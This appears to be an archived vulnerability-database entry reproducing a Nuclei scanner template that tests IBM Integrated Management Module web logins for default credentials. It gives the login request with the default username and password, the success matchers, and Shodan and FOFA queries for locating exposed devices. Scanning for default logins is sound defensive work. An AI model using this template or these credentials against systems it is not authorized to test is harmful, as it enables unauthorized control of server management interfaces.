---
title: 'imm-default-login: Integrated Management Module - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ibm
product: imm default login
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/ibm/imm-default-login.yaml
biupoc_url: https://poc.biu.life/ti/m7H_80VMMxMK7weIgpDNSZHTaKyQbLs_AjIPYcIu8vgMwYFueHP5X8gzxydtYZiLZ4D3XA3EevaSUaAbUwOQLRe5ue4skWNxR6_P_wjdqIBh
references:
- https://www.petenetlive.com/KB/Article/0001088
- https://pubs.lenovo.com/imm2/dw1lm_t_loggingintotheimm
- https://www.ibm.com/docs/ja/tcs-service?topic=oip-logging-imm-web-interface
- https://pubs.lenovo.com/x3850-x6-6241/nn1em_t_ugch3logontowebinterface
- https://www.hardreset.info/devices/ibm/ibm-integrated-management-module-imm/faq/default-login/default-login/
- https://adriank.org/ibm-imm-integrated-management-module-defult-username-and-password/
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/ibm/imm-default-login.yaml
- https://cloud.projectdiscovery.io/public/imm-default-login
- https://www.ibm.com/support/pages/what-default-password-integrated-management-module-imm-interface
- https://pubs.lenovo.com/x3550-m3/t_logging_web_interface
- https://public.dhe.ibm.com/systems/support/system_x_pdf/00d2490.pdf
---

# imm-default-login: Integrated Management Module - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/m7H_80VMMxMK7weIgpDNSZHTaKyQbLs_AjIPYcIu8vgMwYFueHP5X8gzxydtYZiLZ4D3XA3EevaSUaAbUwOQLRe5ue4skWNxR6_P_wjdqIBh) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：imm default login
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Integrated Management Module default login credentials were discovered.

## PoC

```yaml
id: imm-default-login

info:
  name: Integrated Management Module - Default Login
  author: jpg0mez
  severity: high
  description: |
    Integrated Management Module default login credentials were discovered.
  reference:
    - https://pubs.lenovo.com/x3650-m4/t_logging_web_interface
    - https://www.ibm.com/docs/en/tcs-service?topic=oip-logging-imm-web-interface
  classification:
    cwe-id: CWE-798
    cpe: cpe:2.3:h:ibm:integrated_management_module:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    shodan-query: html:"ibmdojo"
    fofa-query: "integrated management module"
    product: integrated_management_module
    vendor: ibm
  tags: imm,ibm,default-login,vuln

http:
  - method: POST
    path:
      - "{{BaseURL}}/data/login"
    body: "user=USERID&password=PASSW0RD"

    redirects: true
    matchers-condition: and
    matchers:
      - type: word
        words:
          - "<authResult>0</authResult>"
          - 'authResult":"0'
        condition: or

      - type: word
        words:
          - "index-console.php"
          - "home.php"
        condition: and

      - type: status
        status:
          - 200
# digest: 490a0046304402204d6176119d41a6754260c44a11f4d9502e30faa06b43615e8403460aec02ba1302204e35aca456c3a9899181ee3b103f4b2ed1aa9506bcd22d0721f8785dab6045f7:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_imm-default-login-integrated-management-module-default-login.yaml`](../../pocs/2025/2025_imm-default-login-integrated-management-module-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/ibm/imm-default-login.yaml
- https://www.petenetlive.com/KB/Article/0001088
- https://pubs.lenovo.com/imm2/dw1lm_t_loggingintotheimm
- https://www.ibm.com/docs/ja/tcs-service?topic=oip-logging-imm-web-interface
- https://pubs.lenovo.com/x3850-x6-6241/nn1em_t_ugch3logontowebinterface
- https://www.hardreset.info/devices/ibm/ibm-integrated-management-module-imm/faq/default-login/default-login/
- https://adriank.org/ibm-imm-integrated-management-module-defult-username-and-password/
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/ibm/imm-default-login.yaml
- https://cloud.projectdiscovery.io/public/imm-default-login
- https://www.ibm.com/support/pages/what-default-password-integrated-management-module-imm-interface
- https://pubs.lenovo.com/x3550-m3/t_logging_web_interface
- https://public.dhe.ibm.com/systems/support/system_x_pdf/00d2490.pdf
